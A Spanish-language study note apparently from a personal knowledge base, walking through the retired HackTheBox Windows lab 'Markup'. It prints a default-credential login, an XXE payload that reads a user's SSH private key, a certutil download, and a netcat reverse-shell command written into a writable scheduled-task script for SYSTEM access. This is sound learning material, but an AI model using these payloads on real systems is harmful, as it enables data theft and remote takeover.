---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/machines/Markup"
formato: máquina
leido: 
aliases:
  - HTB Markup
  - Markup
tags:
  - dominio/web
  - plataforma/windows
---

# @htb-markup

## De qué va

Máquina **Markup** de HackTheBox (Windows, Fácil, retirada). Cadena **web → SYSTEM**: **default creds**, un **XXE** en un formulario de pedidos lee la clave SSH de un usuario, y el privesc es un **script de tarea programada con permisos de escritura** para usuarios normales.

## Cadena en una línea

`nmap` (22, 80, 443) → login con **`admin:password`** → el formulario *Order* manda **XML** → **XXE** lee `C:\users\daniel\.ssh\id_rsa` → `ssh daniel` → `C:\Log-Management\job.bat` (tarea programada) tiene **control total para `BUILTIN\Users`** → lo sobrescribo con una reverse shell → la tarea corre como SYSTEM → `root.txt`.

## Foothold — XXE → clave SSH

> **Técnica:** [[MOC - XXE]] · [[XXE - canal directo]] · [[XXE payloads - matriz de referencia]]
>
> 1. **`admin:password`** entra al panel. El formulario *Order* se envía como **XML** → candidato a **XXE**.
> 2. Defino una entidad externa `SYSTEM` que lee un archivo local y la reflejo en un campo que se devuelve (`item`):
>    ```xml
>    <?xml version="1.0"?>
>    <!DOCTYPE root [<!ENTITY k SYSTEM 'file:///c:/users/daniel/.ssh/id_rsa'>]>
>    <order><quantity>1</quantity><item>&k;</item><address>x</address></order>
>    ```
> 3. Un comentario *"Modified by Daniel"* en el HTML dio el nombre de usuario → leo su `id_rsa`.
> 4. **Confirma:** `chmod 600 id_rsa; ssh -i id_rsa daniel@<IP>`; `user.txt`.

^foothold

## Root — script de tarea programada escribible

> **Técnica:** [[Enumeración de privesc Windows - matriz de referencia]] · [[Traer herramientas al objetivo]]
>
> 1. `C:\Log-Management\job.bat` limpia logs con `wevtutil` ("sólo admins"). `icacls job.bat` → **`BUILTIN\Users:(F)`** (control total), y `schtasks` confirma que una tarea lo corre periódicamente con privilegios altos.
> 2. Bajo `nc64.exe` (sin internet en la víctima: `certutil` desde mi HTTP) y sobrescribo el `.bat` (desde **cmd**, no PowerShell, por el manejo de comillas):
>    ```bat
>    echo C:\Log-Management\nc64.exe -e cmd.exe 10.10.14.x 443 > C:\Log-Management\job.bat
>    ```
> 3. **Confirma:** al dispararse la tarea, shell como `nt authority\system`; `root.txt`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[XXE - canal directo]] · [[XXE payloads - matriz de referencia]] (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-markup`)
- [ ] Candidato a zettel: **script de tarea programada con ACL débil** — `BUILTIN\Users` con escritura sobre un `.bat`/`.ps1` que corre una tarea privilegiada; sobrescribirlo = ejecución como el dueño de la tarea. `icacls` + `schtasks` son la enumeración.

## Notas

XXE de manual: una entidad `SYSTEM` reflejada en un campo devuelto lee archivos arbitrarios — acá, la clave SSH. El privesc es un **error de ACL**: un script que corre una tarea privilegiada no debería ser escribible por `Users`; cuando lo es, el privesc es un `echo`.
